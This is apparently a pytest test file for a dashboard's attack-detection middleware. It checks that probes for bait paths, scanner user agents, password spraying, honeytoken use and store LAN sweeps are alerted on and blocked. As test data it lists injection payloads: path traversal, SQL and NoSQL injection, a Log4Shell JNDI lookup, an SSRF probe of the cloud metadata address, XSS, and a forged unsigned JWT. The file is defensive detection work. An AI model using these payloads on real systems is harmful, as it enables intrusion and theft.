"""Attack watch: the request patterns an AI pen-test agent (ARTEX: ffuf, nuclei, curl, a
headless browser) produces get scored, alerted & blocked; the dashboard's own traffic doesn't."""
from datetime import datetime, timedelta, timezone

import pytest
from sqlalchemy import select

from app import attackwatch
from app.config import settings
from app.database import Asset, ApprovalStatus, AssetRole, AuditEvent, SecurityEvent
from tests.conftest import ADMIN_PASS, ADMIN_USER

ATTACKER = "203.0.113.66"
BROWSER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"


def hit(client, path, ip=ATTACKER, method="GET", **kw):
    headers = {"X-Real-IP": ip, "User-Agent": BROWSER, **kw.pop("headers", {})}
    return client.request(method, path, headers=headers, **kw)


def tripwire(client, original, ip=ATTACKER, **kw):
    """What nginx does with any path the dashboard never requests."""
    return hit(client, attackwatch.TRIPWIRE_PATH, ip=ip, headers={"X-Original-URI": original, **kw.pop("headers", {})}, **kw)


def event(client, kind="hub_probe", key=ATTACKER):
    with client.session_factory() as db:
        return db.scalars(select(SecurityEvent).where(SecurityEvent.kind == kind,
                                                      SecurityEvent.source_key == key)).one_or_none()


# --- classify(): pure ------------------------------------------------------------

@pytest.mark.parametrize("path", ["/.env", "/.git/config", "/swagger.json", "/api-docs", "/graphql", "/mcp",
                                  "/v1/chat/completions", "/wp-admin/", "/backup.zip", "/actuator/health",
                                  "/server-status", "/phpinfo.php", "/.well-known/mcp"])
def test_wordlist_paths_are_bait(path):
    assert attackwatch.classify("GET", path, "", {}, 404, has_session_cookie=False, tripwire=True) == ["bait_path"]


def test_other_unknown_root_paths_score_low():
    assert attackwatch.classify("GET", "/sites", "", {}, 404, has_session_cookie=False, tripwire=True) == ["unknown_path"]


@pytest.mark.parametrize("query", ["id=../../etc/passwd", "u[$ne]=x", "q=' or 1=1", "x=${jndi:ldap://a.oast.fun/a}",
                                   "next=http://169.254.169.254/latest", "q=%3Cscript%3E", "q={{7*7}}"])
def test_injection_strings(query):
    kinds = attackwatch.classify("GET", "/api/v1/assets", query, {}, 200, has_session_cookie=True, tripwire=False)
    assert "injection_payload" in kinds


@pytest.mark.parametrize("ua", ["Fuzz Faster U Fool v2.1.0", "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
                                "curl/8.5.0", "python-requests/2.32", "Mozilla/5.0 HeadlessChrome/131.0", "sqlmap/1.8"])
def test_tool_user_agents_without_a_session(ua):
    kinds = attackwatch.classify("GET", "/api/v1/sites", "", {"user-agent": ua}, 401, has_session_cookie=False, tripwire=False)
    assert kinds == ["tool_user_agent"]
    # An admin scripting the API with curl & a real session isn't scored for the User-Agent
    assert attackwatch.classify("GET", "/api/v1/sites", "", {"user-agent": ua}, 200,
                                has_session_cookie=True, tripwire=False) == []


def test_api_status_codes():
    c = lambda st, m="GET", h=None: attackwatch.classify(m, "/api/v1/alerts/1/status", "", h or {}, st,
                                                         has_session_cookie=True, tripwire=False)
    assert c(405) == ["method_swap"]
    assert c(422, "POST", {"x-requested-with": "aegis"}) == ["bad_input"]
    assert c(403, "POST") == ["no_csrf_header"]
    assert c(403, "POST", {"x-requested-with": "aegis"}) == []    # a viewer refused by role: normal
    assert c(200) == [] and c(401) == []
    assert attackwatch.classify("GET", "/api/swagger.json", "", {}, 404, has_session_cookie=False,
                                tripwire=False) == ["bait_path"]


def test_forged_tokens_and_spoofed_proxy_headers():
    h = {"authorization": "Bearer eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ.", "x-forwarded-for": "127.0.0.1"}
    kinds = attackwatch.classify("GET", "/api/v1/assets", "", h, 401, has_session_cookie=False, tripwire=False)
    assert set(kinds) == {"token_forgery", "spoofed_proxy_header"}
    # Agents use bearer tokens on the ingest routes, legitimately
    assert attackwatch.classify("POST", "/api/v1/ingest/passive", "", {"authorization": "Bearer x"}, 200,
                                has_session_cookie=False, tripwire=False) == []


# --- The middleware end to end -------------------------------------------------------

def test_dashboard_traffic_writes_nothing(admin):
    for path in ("/api/v1/auth/me", "/api/v1/sites", "/api/v1/alerts", "/api/v1/overwatch/priorities"):
        assert hit(admin, path, ip="10.0.5.20").status_code == 200
    with admin.session_factory() as db:
        assert db.scalars(select(SecurityEvent)).all() == []


def test_ffuf_style_path_guessing_is_alerted_and_blocked(admin):
    for p in ("/.env", "/.git/config"):
        tripwire(admin, p)
    row = event(admin)
    assert row.score == 20 and row.indicators == {"bait_path": 2}
    assert row.blocked_until is not None and row.alerted_at is not None
    assert attackwatch.sent_alerts and ATTACKER in attackwatch.sent_alerts[0]
    # The API now refuses that address, even for a real session...
    r = hit(admin, "/api/v1/sites")
    assert r.status_code == 403 and "attack watch" in r.json()["detail"]
    # ...but nobody else
    assert hit(admin, "/api/v1/sites", ip="10.0.5.20").status_code == 200
    with admin.session_factory() as db:
        assert db.scalars(select(AuditEvent).where(AuditEvent.action == "client_blocked")).one().target == ATTACKER


def test_one_alert_per_window_however_long_the_scan(admin):
    for n in range(30):
        tripwire(admin, f"/backup{n}.zip")
    assert len(attackwatch.sent_alerts) == 1
    assert event(admin).hits == 30
    assert len(event(admin).samples) == 20


def test_score_resets_after_the_window(admin, session_factory):
    now = datetime.now(timezone.utc)
    with session_factory() as db:
        attackwatch.record_hub(db, ATTACKER, ["bait_path"], now=now - timedelta(minutes=30))
        row = attackwatch.record_hub(db, ATTACKER, ["bait_path"], now=now)
        db.commit()
    assert row is None and event(admin).score == 10


def test_allowlisted_scanner_is_logged_not_blocked(admin, monkeypatch):
    monkeypatch.setattr(settings, "attack_allow_ips", ["203.0.113.0/24"])
    for p in ("/.env", "/.git/config", "/graphql"):
        tripwire(admin, p)
    assert event(admin).score == 30 and event(admin).blocked_until is None
    assert attackwatch.sent_alerts == []
    assert hit(admin, "/api/v1/sites").status_code == 200


def test_block_minutes_zero_alerts_without_blocking(admin, monkeypatch):
    monkeypatch.setattr(settings, "attack_block_minutes", 0)
    tripwire(admin, "/.env")
    tripwire(admin, "/swagger.json")
    assert attackwatch.sent_alerts and event(admin).blocked_until is None


def test_requests_without_nginx_header_are_never_scored(client):
    client.get(attackwatch.TRIPWIRE_PATH, headers={"X-Original-URI": "/.env"})
    with client.session_factory() as db:
        assert db.scalars(select(SecurityEvent)).all() == []


def test_unknown_api_routes_look_like_real_ones_without_a_session(client):
    # ffuf maps routes by status code: 401 = exists, 404 = doesn't. Now both say 401.
    assert client.get("/api/v1/assets").status_code == 401
    assert client.get("/api/v1/does-not-exist").status_code == 401
    assert client.put("/api/v1/sites").status_code == 401
    # Still counted as a guess
    hit(client, "/api/v1/widgets")
    assert event(client).indicators == {"api_not_found": 1}


def test_unknown_api_routes_still_404_for_a_signed_in_user(admin):
    assert admin.get("/api/v1/does-not-exist").status_code == 404


def test_method_swaps_and_csrf_less_writes_add_up(admin):
    for _ in range(5):
        hit(admin, "/api/v1/sites", method="DELETE")                       # 405, 2 points
    for _ in range(5):
        hit(admin, "/api/v1/alerts/1/status", method="POST", json={"status": "RESOLVED"},
            headers={"X-Requested-With": ""})                              # 403 from the CSRF guard, 2 points
    row = event(admin)
    assert row.indicators["method_swap"] == 5 and row.indicators["no_csrf_header"] == 5
    assert row.blocked_until is not None


def test_password_spraying_gets_the_ip_blocked(client):
    for n in range(10):
        client.post("/api/v1/auth/login", json={"username": f"user{n}", "password": "wrong"},
                    headers={"X-Real-IP": ATTACKER})
    assert event(client).indicators == {"login_failed": 10}
    assert client.post("/api/v1/auth/login", json={"username": ADMIN_USER, "password": ADMIN_PASS},
                       headers={"X-Real-IP": ATTACKER}).status_code == 403
    assert client.post("/api/v1/auth/login", json={"username": ADMIN_USER, "password": ADMIN_PASS},
                       headers={"X-Real-IP": "10.0.5.20"}).status_code == 200


def test_dismiss_lifts_the_block_and_is_audited(admin):
    for p in ("/.env", "/.git/config"):
        tripwire(admin, p)
    row = event(admin)
    events = hit(admin, "/api/v1/attackwatch", ip="10.0.5.20").json()
    assert [e["id"] for e in events] == [row.id] and events[0]["blocked_until"]
    r = hit(admin, f"/api/v1/attackwatch/{row.id}/dismiss", ip="10.0.5.20", method="POST")
    assert r.status_code == 200 and r.json()["status"] == "dismissed"
    assert hit(admin, "/api/v1/sites").status_code == 200
    with admin.session_factory() as db:
        assert db.scalars(select(AuditEvent).where(AuditEvent.action == "attack_event_dismissed")).one()


# --- Bait credentials ---------------------------------------------------------------

def test_bait_env_is_served_and_scored(admin):
    r = tripwire(admin, "/.env")
    assert r.status_code == 200 and attackwatch.canary_password() in r.text
    assert "MERAKI_API_KEY=" in r.text
    assert tripwire(admin, "/.env.bak").status_code == 404


def test_logging_in_with_the_bait_password_is_critical(client):
    r = client.post("/api/v1/auth/login", json={"username": "admin", "password": attackwatch.canary_password()},
                    headers={"X-Real-IP": ATTACKER})
    assert r.status_code == 401
    row = event(client, kind="honeytoken")
    assert row.severity == "CRITICAL" and row.blocked_until is not None
    assert "bait credentials" in attackwatch.sent_alerts[0]


def test_using_the_bait_meraki_key_anywhere_is_critical(client):
    hit(client, "/api/v1/meraki/status", headers={"X-Cisco-Meraki-API-Key": attackwatch.canary_meraki_key()})
    assert event(client, kind="honeytoken").severity == "CRITICAL"


def test_bait_is_stable_and_differs_per_install(monkeypatch):
    a = attackwatch.canary_password()
    assert a == attackwatch.canary_password()
    monkeypatch.setattr(settings, "secret_key", "another-install-secret-key-of-32-chars!")
    assert attackwatch.canary_password() != a


def test_honeytokens_off(admin, monkeypatch):
    monkeypatch.setattr(settings, "attack_honeytokens", False)
    assert tripwire(admin, "/.env").status_code == 404


# --- Stolen password: right password, wrong code ---------------------------------------

def test_repeated_wrong_totp_after_right_password_raises_critical(client):
    from app.auth import new_totp_secret, seal_totp
    from app.database import AdminUser
    with client.session_factory() as db:
        user = db.scalars(select(AdminUser).where(AdminUser.username == ADMIN_USER)).one()
        user.totp_secret = seal_totp(new_totp_secret())
        db.commit()
    for _ in range(3):
        r = client.post("/api/v1/auth/login", json={"username": ADMIN_USER, "password": ADMIN_PASS, "otp": "000000"},
                        headers={"X-Real-IP": "198.51.100.7"})
        assert r.status_code == 401
    row = event(client, kind="stolen_password", key=ADMIN_USER)
    assert row.severity == "CRITICAL" and row.indicators["totp_failures"] == 3
    assert any("stolen" in a for a in attackwatch.sent_alerts)


# --- Store LAN sweeps from the site agent ------------------------------------------------

def sweep(client, token, mac="00:00:00:00:00:99", **over):
    body = {"site_id": "STORE-001", "kind": "arp_sweep", "mac_address": mac, "ip_address": "10.1.1.50",
            "distinct_targets": 120, "window_seconds": 60, "sample_targets": ["10.1.1.1", "10.1.1.2"], **over}
    return client.post("/api/v1/ingest/event", json=body, headers={"Authorization": f"Bearer {token}"})


def test_unknown_device_sweeping_a_store_is_critical(client, agent_token):
    r = sweep(client, agent_token)
    assert r.status_code == 200 and r.json() == {"alerted": True}
    row = event(client, kind="lan_sweep", key="00:00:00:00:00:99")
    assert row.site_id == "STORE-001" and row.severity == "CRITICAL"
    assert "120 addresses in 60 s" in attackwatch.sent_alerts[0]
    # The agent reports again a minute later: no second alert for 6 hours
    assert sweep(client, agent_token).json() == {"alerted": False}


def test_approved_pc_sweeping_is_high_and_routers_are_ignored(client, agent_token, session_factory):
    with session_factory() as db:
        db.add(Asset(site_id="STORE-001", mac_address="00:11:22:33:44:55", ip_address="10.1.1.20",
                     status=ApprovalStatus.APPROVED, role=AssetRole.WORKSTATION))
        db.add(Asset(site_id="STORE-001", mac_address="00:11:22:33:44:01", ip_address="10.1.1.1",
                     status=ApprovalStatus.APPROVED, role=AssetRole.STORE_ROUTER))
        db.commit()
    assert sweep(client, agent_token, mac="00:11:22:33:44:55").json() == {"alerted": True}
    assert event(client, kind="lan_sweep", key="00:11:22:33:44:55").severity == "HIGH"
    assert sweep(client, agent_token, mac="00:11:22:33:44:01").json()["alerted"] is False


def test_sweep_ignore_list(client, agent_token, monkeypatch):
    monkeypatch.setattr(settings, "sweep_ignore_macs", ["00:aa:bb:cc:dd:ee"])
    assert sweep(client, agent_token, mac="00:AA:BB:CC:DD:EE").json()["reason"] == "ignored"


def test_sweep_reports_are_checked_like_observations(client, agent_token):
    assert sweep(client, agent_token, site_id="STORE-002").status_code == 403
    assert sweep(client, agent_token, sample_targets=["not-an-ip"]).status_code == 422
    assert sweep(client, agent_token, distinct_targets=0).status_code == 422
    assert client.post("/api/v1/ingest/event", json={}).status_code == 401


def test_sweeps_show_on_overwatch(admin, agent_token):
    sweep(admin, agent_token)
    for p in ("/.env", "/.git/config"):
        tripwire(admin, p)
    items = hit(admin, "/api/v1/overwatch/priorities", ip="10.0.5.20").json()
    attacks = [i for i in items if i["kind"] == "attack"]
    assert {i["source"] for i in attacks} == {"attackwatch"}
    assert {tuple(i["site_ids"]) for i in attacks} == {("STORE-001",), ("HUB",)}
    assert items[0]["kind"] == "attack"        # an attack in progress outranks patch work


# --- Every route needs a login (ARTEX's api-security playbook: BFLA, unauthenticated access) ---

PUBLIC = {"/api/v1/health", "/api/v1/auth/login", "/api/v1/auth/logout", attackwatch.TRIPWIRE_PATH}


def test_no_route_answers_a_stranger(client):
    from fastapi.routing import APIRoute
    from app.main import app
    checked = 0
    for route in app.routes:
        if not isinstance(route, APIRoute) or route.path in PUBLIC:
            continue
        path = re_path(route.path)
        for method in route.methods - {"HEAD", "OPTIONS"}:
            r = client.request(method, path, json={})
            assert r.status_code == 401, f"{method} {route.path} answered {r.status_code} without a login"
            checked += 1
    assert checked >= 12


def re_path(p):
    import re
    return re.sub(r"\{[^}]+\}", "1", p)
